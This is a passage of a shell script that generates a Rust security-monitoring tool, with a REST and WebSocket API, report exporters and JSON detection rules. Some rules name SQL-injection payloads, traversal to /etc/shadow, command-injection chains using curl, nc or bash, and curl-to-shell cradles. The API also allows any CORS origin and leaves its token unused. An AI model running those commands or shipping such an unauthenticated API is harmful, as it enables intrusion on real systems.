            summary: r.get(11)?, updated_at: parse_ts(r.get(12)?),
        })
    })?;
    let mut out = Vec::new();
    for row in rows { out.push(row?); }
    Ok(out)
}
EOF

# 12. src/reporter/*
cat << 'EOF' > "$PROJECT_DIR/src/reporter/mod.rs"
pub mod csv_export;
pub mod jsonl;
pub mod markdown;
EOF

cat << 'EOF' > "$PROJECT_DIR/src/reporter/jsonl.rs"
use crate::error::Result;
use crate::models::SecurityAlert;
use std::fs::{self, OpenOptions};
use std::io::Write;
use std::path::Path;

pub fn append_jsonl_alert<P: AsRef<Path>>(path: P, alert: &SecurityAlert) -> Result<()> {
    if let Some(parent) = path.as_ref().parent() { fs::create_dir_all(parent)?; }
    let json = serde_json::to_string(alert)?;
    let mut file = OpenOptions::new().create(true).append(true).open(path)?;
    writeln!(file, "{}", json)?;
    Ok(())
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/reporter/markdown.rs"
use crate::models::{IncidentCase, SecurityAlert, Severity};
use chrono::Utc;

pub fn render_markdown_report(alerts: &[SecurityAlert], incidents: &[IncidentCase]) -> String {
    let mut md = String::new();
    let now = Utc::now().format("%Y-%m-%d %H:%M:%S UTC");
    let count_sev = |target: Severity| alerts.iter().filter(|a| a.severity == target).count();
    md.push_str("# Rust Sentinel Enterprise — Security Incident Report\n\n");
    md.push_str(&format!("**Generated:** {}\n\n## 1. Executive Summary\n\n", now));
    md.push_str(&format!("- **Total Alerts:** {}\n- **Correlated Incidents:** {}\n- **Severity Breakdown:** Critical: {} | High: {} | Medium: {} | Low: {}\n\n",
        alerts.len(), incidents.len(), count_sev(Severity::Critical), count_sev(Severity::High), count_sev(Severity::Medium), count_sev(Severity::Low)));
    md.push_str("## 2. Correlated Multi-Stage Incidents\n\n");
    if incidents.is_empty() {
        md.push_str("_No multi-stage kill-chain incidents detected._\n\n");
    } else {
        md.push_str("| Incident ID | Severity | Risk Score | Actor IP | Tactics | Alerts |\n|---|---|---|---|---|---|\n");
        for inc in incidents {
            md.push_str(&format!("| `{}` | **{}** | {}/100 | `{}` | {} | {} |\n",
                inc.id, inc.severity, inc.risk_score, inc.primary_actor_ip.as_deref().unwrap_or("N/A"), inc.tactics.join(" -> "), inc.alert_count));
        }
        md.push('\n');
    }
    md.push_str("## 3. Alert Timeline (Most Recent)\n\n");
    for alert in alerts.iter().take(100) {
        md.push_str(&format!("### [{}] {} — {} (`{}`)\n- **Timestamp:** {}\n- **MITRE ATT&CK:** {} ({})\n- **Source IP:** `{}` ({})\n- **Status:** {}\n",
            alert.severity, alert.id.unwrap_or(0), alert.rule_name, alert.rule_id, alert.timestamp.format("%Y-%m-%d %H:%M:%S UTC"),
            alert.mitre_id, alert.mitre_tactic, alert.src_ip.as_deref().unwrap_or("local"), alert.ip_scope.as_deref().unwrap_or("N/A"), alert.status));
        if let Some(ref notes) = alert.analyst_notes { md.push_str(&format!("- **Analyst Notes:** {}\n", notes)); }
        md.push_str(&format!("- **Raw Evidence:** `{}`\n\n", alert.raw_log));
    }
    md
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/reporter/csv_export.rs"
use crate::models::SecurityAlert;

pub fn render_csv_report(alerts: &[SecurityAlert]) -> String {
    let mut out = String::from("id,timestamp,severity,risk_score,rule_id,rule_name,mitre_tactic,mitre_id,src_ip,ip_scope,user,status,incident_id\n");
    for a in alerts {
        let esc = |s: &str| format!("\"{}\"", s.replace('"', "\"\""));
        out.push_str(&format!("{},{},{},{},{},{},{},{},{},{},{},{},{}\n",
            a.id.unwrap_or(0), esc(&a.timestamp.to_rfc3339()), a.severity, a.risk_score, esc(&a.rule_id), esc(&a.rule_name),
            esc(&a.mitre_tactic), esc(&a.mitre_id), esc(a.src_ip.as_deref().unwrap_or("")), esc(a.ip_scope.as_deref().unwrap_or("")),
            esc(a.user.as_deref().unwrap_or("")), a.status, esc(a.incident_id.as_deref().unwrap_or(""))));
    }
    out
}
EOF

# 13. src/api/*
cat << 'EOF' > "$PROJECT_DIR/src/api/mod.rs"
pub mod rest;
pub mod server;
pub mod ws;

use crate::collector::CollectorMetrics;
use crate::engine::rule_loader::CompiledRule;
use crate::models::{RawEvent, WsEnvelope};
use crate::storage::Database;
use std::sync::Arc;
use std::time::Instant;
use tokio::sync::{broadcast, mpsc, RwLock};

#[derive(Clone)]
pub struct AppState {
    pub db: Database,
    pub rules: Arc<RwLock<Vec<CompiledRule>>>,
    pub ws_tx: broadcast::Sender<WsEnvelope>,
    pub raw_tx: mpsc::Sender<RawEvent>,
    pub metrics: Arc<CollectorMetrics>,
    pub start_time: Instant,
    pub rules_dir: String,
    #[allow(dead_code)]
    pub api_token: String,
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/api/ws.rs"
use crate::api::AppState;
use axum::{extract::{ws::{Message, WebSocket, WebSocketUpgrade}, State}, response::IntoResponse};
use futures_util::{SinkExt, StreamExt};

pub async fn ws_live_handler(ws: WebSocketUpgrade, State(state): State<AppState>) -> impl IntoResponse {
    ws.on_upgrade(move |socket| handle_socket(socket, state))
}

async fn handle_socket(socket: WebSocket, state: AppState) {
    let (mut sender, mut receiver) = socket.split();
    let mut rx = state.ws_tx.subscribe();
    let send_task = tokio::spawn(async move {
        while let Ok(envelope) = rx.recv().await {
            if let Ok(json) = serde_json::to_string(&envelope) {
                if sender.send(Message::Text(json)).await.is_err() { break; }
            }
        }
    });
    let recv_task = tokio::spawn(async move {
        while let Some(Ok(msg)) = receiver.next().await {
            if matches!(msg, Message::Close(_)) { break; }
        }
    });
    tokio::select! { _ = send_task => {}, _ = recv_task => {} }
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/api/rest.rs"
use crate::api::AppState;
use crate::collector::simulator::run_attack_simulation;
use crate::engine::rule_loader::{load_rules_dir, CompiledRule};
use crate::models::{AlertStatus, RuleDefinition, Severity};
use crate::reporter::{csv_export, markdown};
use crate::storage::{alerts_repo, events_repo, incidents_repo};
use axum::{extract::{Path, Query, State}, http::{header, StatusCode}, response::{Html, IntoResponse}, Json};
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::collections::HashMap;

pub async fn serve_portal() -> impl IntoResponse { Html(include_str!("../../web/index.html")) }

pub async fn health_handler(State(state): State<AppState>) -> impl IntoResponse {
    let (ingested, dropped) = state.metrics.snapshot();
    Json(json!({ "status": "ok", "version": env!("CARGO_PKG_VERSION"), "uptime_secs": state.start_time.elapsed().as_secs(), "events_ingested": ingested, "events_dropped": dropped, "db_ok": events_repo::count_events(&state.db).is_ok() }))
}

pub async fn stats_handler(State(state): State<AppState>) -> impl IntoResponse {
    let total_events = events_repo::count_events(&state.db).unwrap_or(0);
    let alerts = alerts_repo::list_recent_alerts(&state.db, 500).unwrap_or_default();
    let incidents = incidents_repo::list_incidents(&state.db).unwrap_or_default();
    let mut sev_counts: HashMap<String, usize> = HashMap::new();
    let mut ip_counts: HashMap<String, usize> = HashMap::new();
    let mut mitre_counts: HashMap<String, usize> = HashMap::new();
    for a in &alerts {
        *sev_counts.entry(a.severity.to_string()).or_insert(0) += 1;
        if let Some(ref ip) = a.src_ip { *ip_counts.entry(ip.clone()).or_insert(0) += 1; }
        *mitre_counts.entry(a.mitre_tactic.clone()).or_insert(0) += 1;
    }
    let mut top_ips: Vec<(String, usize)> = ip_counts.into_iter().collect();
    top_ips.sort_by(|a, b| b.1.cmp(&a.1));
    top_ips.truncate(10);
    let uptime = state.start_time.elapsed().as_secs_f64().max(1.0);
    let (ingested, dropped) = state.metrics.snapshot();
    Json(json!({ "eps": ((ingested as f64 / uptime) * 10.0).round() / 10.0, "total_events": total_events, "total_alerts": alerts.len(), "open_incidents": incidents.len(), "dropped_events": dropped, "severity_counts": sev_counts, "top_ips": top_ips, "mitre_coverage": mitre_counts }))
}

#[derive(Deserialize)]
pub struct AlertQuery { pub limit: Option<usize>, pub severity: Option<String>, pub q: Option<String> }

pub async fn list_alerts_handler(State(state): State<AppState>, Query(query): Query<AlertQuery>) -> impl IntoResponse {
    let limit = query.limit.unwrap_or(100).min(500);
    let mut alerts = match alerts_repo::list_recent_alerts(&state.db, limit) { Ok(a) => a, Err(e) => return (StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response() };
    if let Some(sev) = query.severity.as_deref() { let u = sev.to_uppercase(); alerts.retain(|a| a.severity.to_string() == u); }
    if let Some(q) = query.q.as_deref() {
        let ql = q.to_lowercase();
        alerts.retain(|a| a.rule_name.to_lowercase().contains(&ql) || a.raw_log.to_lowercase().contains(&ql) || a.src_ip.as_deref().map(|ip| ip.contains(&ql)).unwrap_or(false));
    }
    Json(alerts).into_response()
}

#[derive(Deserialize)]
pub struct TriagePayload { pub status: Option<AlertStatus>, pub assignee: Option<String>, pub analyst_notes: Option<String> }

pub async fn triage_alert_handler(State(state): State<AppState>, Path(id): Path<i64>, Json(payload): Json<TriagePayload>) -> impl IntoResponse {
    match alerts_repo::update_alert_triage(&state.db, id, payload.status, payload.assignee, payload.analyst_notes) {
        Ok(()) => (StatusCode::OK, Json(json!({ "ok": true, "id": id }))).into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response(),
    }
}

pub async fn list_incidents_handler(State(state): State<AppState>) -> impl IntoResponse {
    match incidents_repo::list_incidents(&state.db) { Ok(incs) => Json(incs).into_response(), Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response() }
}

pub async fn list_rules_handler(State(state): State<AppState>) -> impl IntoResponse {
    let rules = state.rules.read().await;
    let defs: Vec<RuleDefinition> = rules.iter().map(|r| r.def.clone()).collect();
    Json(defs)
}

pub async fn add_rule_handler(State(state): State<AppState>, Json(def): Json<RuleDefinition>) -> impl IntoResponse {
    let compiled = match CompiledRule::compile(def) { Ok(c) => c, Err(e) => return (StatusCode::BAD_REQUEST, Json(json!({ "error": e.to_string() }))).into_response() };
    let mut rules = state.rules.write().await;
    rules.retain(|r| r.def.id != compiled.def.id);
    rules.push(compiled);
    (StatusCode::CREATED, Json(json!({ "ok": true }))).into_response()
}

pub async fn reload_rules_handler(State(state): State<AppState>) -> impl IntoResponse {
    match load_rules_dir(&state.rules_dir) {
        Ok(fresh) => { let count = fresh.len(); *state.rules.write().await = fresh; (StatusCode::OK, Json(json!({ "ok": true, "rules_loaded": count }))).into_response() }
        Err(e) => (StatusCode::BAD_REQUEST, Json(json!({ "error": e.to_string() }))).into_response(),
    }
}

#[derive(Deserialize)]
pub struct RegexTestPayload { pub pattern: String, pub sample_logs: Vec<String> }

#[derive(Serialize)]
pub struct RegexMatchResult { pub line: String, pub matched: bool, pub captures: HashMap<String, String> }

pub async fn test_rule_regex_handler(Json(payload): Json<RegexTestPayload>) -> impl IntoResponse {
    let re = match Regex::new(&payload.pattern) { Ok(r) => r, Err(e) => return (StatusCode::BAD_REQUEST, Json(json!({ "error": e.to_string() }))).into_response() };
    let names: Vec<String> = re.capture_names().flatten().map(String::from).collect();
    let results: Vec<RegexMatchResult> = payload.sample_logs.into_iter().map(|line| {
        let mut captures = HashMap::new();
        let matched = if let Some(caps) = re.captures(&line) {
            for name in &names { if let Some(m) = caps.name(name) { captures.insert(name.clone(), m.as_str().to_string()); } }
            true
        } else { false };
        RegexMatchResult { line, matched, captures }
    }).collect();
    Json(results).into_response()
}

pub async fn simulate_handler(State(state): State<AppState>) -> impl IntoResponse {
    let tx = state.raw_tx.clone();
    let metrics = state.metrics.clone();
    tokio::spawn(async move { run_attack_simulation(tx, metrics, 250).await; });
    (StatusCode::ACCEPTED, Json(json!({ "ok": true, "message": "Simulation started" })))
}

pub async fn export_markdown_handler(State(state): State<AppState>) -> impl IntoResponse {
    let alerts = alerts_repo::list_recent_alerts(&state.db, 500).unwrap_or_default();
    let incidents = incidents_repo::list_incidents(&state.db).unwrap_or_default();
    let md = markdown::render_markdown_report(&alerts, &incidents);
    ([(header::CONTENT_TYPE, "text/markdown; charset=utf-8"), (header::CONTENT_DISPOSITION, "attachment; filename=\"incident_report.md\"")], md)
}

pub async fn export_csv_handler(State(state): State<AppState>) -> impl IntoResponse {
    let alerts = alerts_repo::list_recent_alerts(&state.db, 1000).unwrap_or_default();
    let csv = csv_export::render_csv_report(&alerts);
    ([(header::CONTENT_TYPE, "text/csv; charset=utf-8"), (header::CONTENT_DISPOSITION, "attachment; filename=\"alerts_export.csv\"")], csv)
}

#[allow(dead_code)]
fn _unused_sev(_s: Severity, _v: Value) {}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/api/server.rs"
use crate::api::{rest, ws, AppState};
use axum::{routing::{get, patch, post}, Router};
use tower_http::cors::{Any, CorsLayer};
use tracing::info;

pub async fn run_api_server(state: AppState, bind_addr: &str) -> anyhow::Result<()> {
    let cors = CorsLayer::new().allow_origin(Any).allow_methods(Any).allow_headers(Any);
    let app = Router::new()
        .route("/", get(rest::serve_portal))
        .route("/api/health", get(rest::health_handler))
        .route("/api/stats", get(rest::stats_handler))
        .route("/api/alerts", get(rest::list_alerts_handler))
        .route("/api/alerts/:id", patch(rest::triage_alert_handler))
        .route("/api/incidents", get(rest::list_incidents_handler))
        .route("/api/rules", get(rest::list_rules_handler).post(rest::add_rule_handler))
        .route("/api/rules/reload", post(rest::reload_rules_handler))
        .route("/api/rules/test", post(rest::test_rule_regex_handler))
        .route("/api/simulate", post(rest::simulate_handler))
        .route("/api/export/markdown", get(rest::export_markdown_handler))
        .route("/api/export/csv", get(rest::export_csv_handler))
        .route("/ws/live", get(ws::ws_live_handler))
        .layer(cors)
        .with_state(state);

    let listener = tokio::net::TcpListener::bind(bind_addr).await?;
    info!(url = %format!("http://{}", bind_addr), "Rust Sentinel Web SOC Portal listening");
    axum::serve(listener, app).await?;
    Ok(())
}
EOF

# 14. src/main.rs
cat << 'EOF' > "$PROJECT_DIR/src/main.rs"
mod api;
mod collector;
mod config;
mod engine;
mod error;
mod intel;
mod models;
mod parser;
mod reporter;
mod storage;

use crate::api::AppState;
use crate::collector::file_tailer::{run_file_tailer, CheckpointStore};
use crate::collector::journald::run_journald_collector;
use crate::collector::simulator::run_attack_simulation;
use crate::collector::CollectorMetrics;
use crate::config::AppConfig;
use crate::engine::rule_loader::load_rules_dir;
use crate::engine::DetectionEngine;
use crate::intel::IocStore;
use crate::models::WsEnvelope;
use crate::reporter::jsonl::append_jsonl_alert;
use crate::storage::{alerts_repo, events_repo, incidents_repo, Database};
use clap::Parser;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Instant;
use tokio::sync::{broadcast, mpsc, RwLock};
use tokio::time::{interval, Duration};
use tracing::{error, info};

#[derive(Parser, Debug)]
#[command(name = "rust-sentinel-enterprise", version)]
struct Cli {
    #[arg(long, default_value = "config.toml")]
    config: PathBuf,
    #[arg(short = 'l', long = "log-file")]
    log_files: Vec<String>,
    #[arg(long)]
    from_start: bool,
    #[arg(long)]
    simulate: bool,
    #[arg(long, default_value_t = 350)]
    simulate_interval_ms: u64,
    #[arg(long)]
    bind: Option<String>,
    #[arg(long)]
    validate_rules: bool,
}

#[tokio::main]
async fn main() -> anyhow::Result<()> {
    let cli = Cli::parse();
    let cfg = AppConfig::load_from_file(&cli.config)?;

    tracing_subscriber::fmt()
        .with_env_filter(tracing_subscriber::EnvFilter::try_from_default_env().unwrap_or_else(|_| tracing_subscriber::EnvFilter::new(&cfg.general.log_level)))
        .init();

    let rules = load_rules_dir(&cfg.engine.rules_dir)?;
    if cli.validate_rules {
        info!(count = rules.len(), "All rules validated successfully");
        return Ok(());
    }

    let intel = IocStore::load(&cfg.engine.intel_file, &cfg.engine.allowlist_file)?;
    let db = Database::open(&cfg.storage.db_path)?;
    let rules_arc = Arc::new(RwLock::new(rules));
    let intel_arc = Arc::new(RwLock::new(intel));
    let metrics = Arc::new(CollectorMetrics::default());
    let checkpoints = CheckpointStore::load(PathBuf::from(&cfg.storage.checkpoint_file));

    let (raw_tx, mut raw_rx) = mpsc::channel(cfg.general.channel_capacity);
    let (ws_tx, _) = broadcast::channel::<WsEnvelope>(512);
    let start_time = Instant::now();

    let want_journald = cfg.collectors.enable_journald || cli.log_files.iter().any(|f| f == "journald");
    if want_journald {
        let tx = raw_tx.clone();
        let m = metrics.clone();
        let backfill = if cli.from_start { cfg.collectors.journald_backfill_lines } else { 0 };
        tokio::spawn(run_journald_collector(tx, m, backfill));
    }

    let mut files = cfg.collectors.watch_files.clone();
    for f in cli.log_files.iter().filter(|f| *f != "journald") { files.push(f.clone()); }
    for f in files {
        tokio::spawn(run_file_tailer(PathBuf::from(f), cli.from_start, raw_tx.clone(), metrics.clone(), checkpoints.clone()));
    }

    if cli.simulate {
        tokio::spawn(run_attack_simulation(raw_tx.clone(), metrics.clone(), cli.simulate_interval_ms));
    }

    if cfg.api.enabled {
        let bind_addr = cli.bind.unwrap_or_else(|| cfg.api.bind_addr.clone());
        let app_state = AppState {
            db: db.clone(), rules: rules_arc.clone(), ws_tx: ws_tx.clone(), raw_tx: raw_tx.clone(),
            metrics: metrics.clone(), start_time, rules_dir: cfg.engine.rules_dir.clone(), api_token: cfg.api.api_token.clone(),
        };
        tokio::spawn(async move {
            if let Err(e) = api::server::run_api_server(app_state, &bind_addr).await {
                error!(error = %e, "API server failed");
            }
        });
    }

    {
        let ws_tx = ws_tx.clone();
        let metrics = metrics.clone();
        tokio::spawn(async move {
            let mut ticker = interval(Duration::from_secs(2));
            loop {
                ticker.tick().await;
                let (ingested, dropped) = metrics.snapshot();
                let uptime = start_time.elapsed().as_secs_f64().max(1.0);
                let eps = ((ingested as f64 / uptime) * 10.0).round() / 10.0;
                let _ = ws_tx.send(WsEnvelope::Telemetry { eps, total_events: ingested, dropped });
            }
        });
    }

    let mut engine = DetectionEngine::new(rules_arc, intel_arc, &cfg.engine);
    let mut gc_timer = interval(Duration::from_secs(cfg.engine.window_gc_interval_secs));
    let jsonl_path = cfg.alerts.jsonl_output.clone();
    let default_host = cfg.general.node_name.clone();

    info!("Rust Sentinel Enterprise pipeline active. Press Ctrl+C to stop.");
    loop {
        tokio::select! {
            _ = tokio::signal::ctrl_c() => {
                info!("Shutdown signal received; persisting checkpoints...");
                let _ = checkpoints.persist().await;
                break;
            }
            _ = gc_timer.tick() => {
                engine.run_gc();
                let _ = checkpoints.persist().await;
            }
            Some(raw) = raw_rx.recv() => {
                let event = parser::parse_event(raw, &default_host);
                if let Err(e) = events_repo::insert_event(&db, &event) { error!(error = %e, "Failed to persist event"); }
                let (alerts, incidents) = engine.process_event(&event).await;
                for inc in incidents {
                    if let Err(e) = incidents_repo::upsert_incident(&db, &inc) { error!(error = %e, "Failed to upsert incident"); }
                    let _ = ws_tx.send(WsEnvelope::IncidentUpdated(inc));
                }
                for mut alert in alerts {
                    if let Err(e) = alerts_repo::insert_alert(&db, &mut alert) { error!(error = %e, "Failed to persist alert"); }
                    if let Err(e) = append_jsonl_alert(&jsonl_path, &alert) { error!(error = %e, "Failed to append JSONL alert"); }
                    let _ = ws_tx.send(WsEnvelope::Alert(alert));
                }
            }
        }
    }
    Ok(())
}
EOF

# 15. rules/*.json
cat << 'EOF' > "$PROJECT_DIR/rules/auth_ssh.json"
[
  {
    "id": "AUTH-SSH-001",
    "enabled": true,
    "name": "SSH Brute-Force / Credential Stuffing",
    "description": "Detects repeated failed SSH password attempts from the same source IP.",
    "severity": "HIGH",
    "mitre": { "tactic": "Credential Access", "technique_id": "T1110.001", "technique_name": "Brute Force: Password Guessing", "sub_technique_id": "001" },
    "pattern": "(?i)Failed password for (?:invalid user )?(?P<user>\\S+) from (?P<ip>\\d{1,3}(?:\\.\\d{1,3}){3})",
    "threshold": 3, "window_secs": 60, "cooldown_secs": 30, "requires_prior_rule": null,
    "recommended_actions": ["Verify whether source IP is authorized.", "Block offending IP via UFW/fail2ban if unauthorized.", "Enforce SSH key-only authentication."]
  },
  {
    "id": "AUTH-SSH-002",
    "enabled": true,
    "name": "Successful SSH Login After Brute-Force",
    "description": "High-fidelity alert triggered when a login succeeds after prior SSH failures from the same IP.",
    "severity": "CRITICAL",
    "mitre": { "tactic": "Initial Access", "technique_id": "T1078", "technique_name": "Valid Accounts", "sub_technique_id": null },
    "pattern": "(?i)Accepted (?:password|publickey) for (?P<user>\\S+) from (?P<ip>\\d{1,3}(?:\\.\\d{1,3}){3})",
    "threshold": 1, "window_secs": 120, "cooldown_secs": 60, "requires_prior_rule": "AUTH-SSH-001",
    "recommended_actions": ["Immediately inspect active SSH sessions.", "Rotate credentials for the compromised account."]
  },
  {
    "id": "AUTH-PAM-001",
    "enabled": true,
    "name": "PAM Authentication Failure",
    "description": "Detects local or remote authentication failures recorded by PAM.",
    "severity": "MEDIUM",
    "mitre": { "tactic": "Credential Access", "technique_id": "T1110", "technique_name": "Brute Force", "sub_technique_id": null },
    "pattern": "(?i)authentication failure",
    "threshold": 1, "window_secs": 60, "cooldown_secs": 15, "requires_prior_rule": null,
    "recommended_actions": ["Confirm whether the user mistyped a password or an unauthorized login was attempted."]
  }
]
EOF

cat << 'EOF' > "$PROJECT_DIR/rules/web_owasp.json"
[
  {
    "id": "WEB-001",
    "enabled": true,
    "name": "SQL Injection (SQLi) Attempt",
    "description": "Detects common SQL injection payloads in URL paths or query strings.",
    "severity": "CRITICAL",
    "mitre": { "tactic": "Initial Access", "technique_id": "T1190", "technique_name": "Exploit Public-Facing Application", "sub_technique_id": null },
    "pattern": "(?i)(?P<ip>\\d{1,3}(?:\\.\\d{1,3}){3}).*(?:UNION\\s+SELECT|OR\\s+1=1|DROP\\s+TABLE|'--|%27%20OR|SLEEP\\(\\d+\\))",
    "threshold": 1, "window_secs": 60, "cooldown_secs": 20, "requires_prior_rule": null,
    "recommended_actions": ["Review application endpoint for parameterized query compliance."]
  },
  {
    "id": "WEB-002",
    "enabled": true,
    "name": "Directory / Path Traversal Probe",
    "description": "Detects path traversal sequences targeting sensitive files.",
    "severity": "HIGH",
    "mitre": { "tactic": "Discovery", "technique_id": "T1083", "technique_name": "File and Directory Discovery", "sub_technique_id": null },
    "pattern": "(?i)(?:\\.\\./\\.\\./|%2e%2e%2f|/etc/passwd|/etc/shadow|win\\.ini)",
    "threshold": 1, "window_secs": 60, "cooldown_secs": 20, "requires_prior_rule": null,
    "recommended_actions": ["Verify web server returned 403/404 and no file contents were leaked."]
  },
  {
    "id": "WEB-003",
    "enabled": true,
    "name": "OS Command Injection Payload",
    "description": "Detects shell metacharacters chained with Linux commands in HTTP requests.",
    "severity": "CRITICAL",
    "mitre": { "tactic": "Execution", "technique_id": "T1059", "technique_name": "Command and Scripting Interpreter", "sub_technique_id": null },
    "pattern": "(?i)(?P<ip>\\d{1,3}(?:\\.\\d{1,3}){3}).*(?:;\\s*(?:cat|ls|id|whoami|wget|curl|nc|bash)|\\|\\s*(?:sh|bash))",
    "threshold": 1, "window_secs": 60, "cooldown_secs": 20, "requires_prior_rule": null,
    "recommended_actions": ["Check web server process tree for unexpected child shells."]
  },
  {
    "id": "WEB-004",
    "enabled": true,
    "name": "Aggressive Web Enumeration / 404 Scanning",
    "description": "Detects automated directory scanners probing sensitive paths.",
    "severity": "MEDIUM",
    "mitre": { "tactic": "Reconnaissance", "technique_id": "T1595.003", "technique_name": "Active Scanning: Wordlist Scanning", "sub_technique_id": "003" },
    "pattern": "(?i)(?P<ip>\\d{1,3}(?:\\.\\d{1,3}){3}).*\"(?:GET|HEAD) /(?:\\.env|wp-admin|phpmyadmin|admin|config|backup).*\" 404",
    "threshold": 3, "window_secs": 30, "cooldown_secs": 30, "requires_prior_rule": null,
    "recommended_actions": ["Monitor for follow-up exploitation attempts from the same IP."]
  }
]
EOF

cat << 'EOF' > "$PROJECT_DIR/rules/linux_privesc.json"
[
  {
    "id": "SYS-001",
    "enabled": true,
    "name": "Privilege Escalation via Sudo",
    "description": "Matches Parrot OS / Debian sudo COMMAND= executions and root PAM sessions.",
    "severity": "MEDIUM",
    "mitre": { "tactic": "Privilege Escalation", "technique_id": "T1548.003", "technique_name": "Sudo and Sudo Caching", "sub_technique_id": "003" },
    "pattern": "(?i)(?:sudo(?:\\[\\d+\\])?:.*)?(?:COMMAND=|session opened for user root)",
    "threshold": 1, "window_secs": 60, "cooldown_secs": 5, "requires_prior_rule": null,
    "recommended_actions": ["Verify the executed command matches authorized administration activity."]
  },
  {
    "id": "EXEC-001",
    "enabled": true,
    "name": "Suspicious Remote Script Fetch (curl/wget piped to shell)",
    "description": "Detects download-and-execute cradle patterns.",
    "severity": "CRITICAL",
    "mitre": { "tactic": "Execution", "technique_id": "T1059.004", "technique_name": "Unix Shell", "sub_technique_id": "004" },
    "pattern": "(?i)(?:curl|wget)\\s+.*\\|\\s*(?:sh|bash|zsh)",
    "threshold": 1, "window_secs": 60, "cooldown_secs": 30, "requires_prior_rule": null,
    "recommended_actions": ["Inspect the downloaded script and check for persistence."]
  }
]
EOF

cat << 'EOF' > "$PROJECT_DIR/rules/network_firewall.json"
[
  {
    "id": "NET-001",
    "enabled": true,
    "name": "Firewall Rule Modification (UFW/iptables/nftables)",
    "description": "Detects runtime firewall policy changes.",
    "severity": "HIGH",
    "mitre": { "tactic": "Defense Evasion", "technique_id": "T1562.004", "technique_name": "Disable or Modify System Firewall", "sub_technique_id": "004" },
    "pattern": "(?i)(?:ufw|iptables|nftables).*(?:allow|deny|reject|delete|flush)",
    "threshold": 1, "window_secs": 60, "cooldown_secs": 15, "requires_prior_rule": null,
    "recommended_actions": ["Confirm change was part of an approved maintenance window."]
  }
]
EOF

# 16. intel/*
cat << 'EOF' > "$PROJECT_DIR/intel/threat_intel.json"
[
  { "indicator": "185.220.101.45", "ioc_type": "ip", "reputation": "MALICIOUS", "category": "TOR Exit Node / Brute-Force Actor", "confidence": 92 },
  { "indicator": "45.33.32.156", "ioc_type": "ip", "reputation": "SUSPICIOUS", "category": "Known Automated Web Scanner", "confidence": 80 },
  { "indicator": "203.0.113.99", "ioc_type": "ip", "reputation": "MALICIOUS", "category": "Simulated Red-Team C2 Host", "confidence": 95 },
  { "indicator": "sqlmap", "ioc_type": "user_agent", "reputation": "MALICIOUS", "category": "Automated SQL Injection Tool", "confidence": 98 },
  { "indicator": "nikto", "ioc_type": "user_agent", "reputation": "SUSPICIOUS", "category": "Web Vulnerability Scanner", "confidence": 85 }
]
EOF

cat << 'EOF' > "$PROJECT_DIR/intel/allowlist.json"
[
  "10.0.1.18"
]
EOF

# 17. web/index.html
cat << 'EOF' > "$PROJECT_DIR/web/index.html"
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Rust Sentinel Enterprise — SOC Command Portal</title>
  <style>
    :root { --bg:#0b0f17; --panel:#111827; --panel-2:#161f30; --border:#243044; --text:#e5e7eb; --muted:#94a3b8; --accent:#38bdf8; --crit:#ef4444; --high:#f97316; --med:#eab308; --low:#22c55e; --mono:ui-monospace,SFMono-Regular,Menlo,Monaco,Consolas,monospace; --sans:Inter,-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif; }
    * { box-sizing:border-box; margin:0; padding:0; }
    body { background:var(--bg); color:var(--text); font-family:var(--sans); font-size:13px; line-height:1.45; min-height:100vh; }
    header { display:flex; align-items:center; justify-content:space-between; padding:12px 20px; background:var(--panel); border-bottom:1px solid var(--border); position:sticky; top:0; z-index:20; }
    .brand { display:flex; align-items:center; gap:10px; font-weight:700; letter-spacing:0.04em; }
    .brand span.ver { font-size:11px; color:var(--accent); font-family:var(--mono); background:rgba(56,189,248,0.12); padding:2px 6px; border-radius:4px; }
    .header-actions { display:flex; align-items:center; gap:8px; flex-wrap:wrap; }
    .badge-live { display:inline-flex; align-items:center; gap:6px; padding:4px 10px; border-radius:999px; font-family:var(--mono); font-size:11px; font-weight:600; background:rgba(34,197,94,0.14); color:var(--low); border:1px solid rgba(34,197,94,0.35); }
    .badge-live.offline { background:rgba(234,179,8,0.14); color:var(--med); border-color:rgba(234,179,8,0.35); }
    .dot { width:7px; height:7px; border-radius:50%; background:currentColor; }
    button,.btn { background:var(--panel-2); color:var(--text); border:1px solid var(--border); padding:6px 12px; border-radius:6px; font-size:12px; cursor:pointer; text-decoration:none; display:inline-flex; align-items:center; gap:6px; }
    button:hover,.btn:hover { border-color:var(--accent); background:#1e293b; }
    button.primary { background:rgba(56,189,248,0.16); border-color:var(--accent); color:#e0f2fe; }
    button.danger { background:rgba(239,68,68,0.14); border-color:rgba(239,68,68,0.5); color:#fecaca; }
    nav.tabs { display:flex; gap:4px; padding:8px 20px 0; background:var(--panel); border-bottom:1px solid var(--border); }
    nav.tabs button { border:none; border-bottom:2px solid transparent; border-radius:6px 6px 0 0; background:transparent; color:var(--muted); padding:8px 14px; font-weight:600; }
    nav.tabs button.active { color:var(--accent); border-bottom-color:var(--accent); background:var(--bg); }
    main { padding:18px 20px 40px; max-width:1500px; margin:0 auto; }
    .kpi-grid { display:grid; grid-template-columns:repeat(auto-fit,minmax(175px,1fr)); gap:12px; margin-bottom:16px; }
    .kpi { background:var(--panel); border:1px solid var(--border); border-radius:8px; padding:12px 14px; }
    .kpi .label { color:var(--muted); font-size:11px; text-transform:uppercase; letter-spacing:0.05em; }
    .kpi .value { font-size:24px; font-weight:700; font-family:var(--mono); margin-top:4px; }
    .kpi .value.crit { color:var(--crit); } .kpi .value.high { color:var(--high); } .kpi .value.accent { color:var(--accent); }
    .card { background:var(--panel); border:1px solid var(--border); border-radius:8px; overflow:hidden; margin-bottom:16px; }
    .card-header { display:flex; align-items:center; justify-content:space-between; padding:10px 14px; background:var(--panel-2); border-bottom:1px solid var(--border); gap:10px; flex-wrap:wrap; }
    .card-title { font-weight:600; font-size:13px; } .card-body { padding:14px; }
    .filters { display:flex; gap:8px; flex-wrap:wrap; align-items:center; }
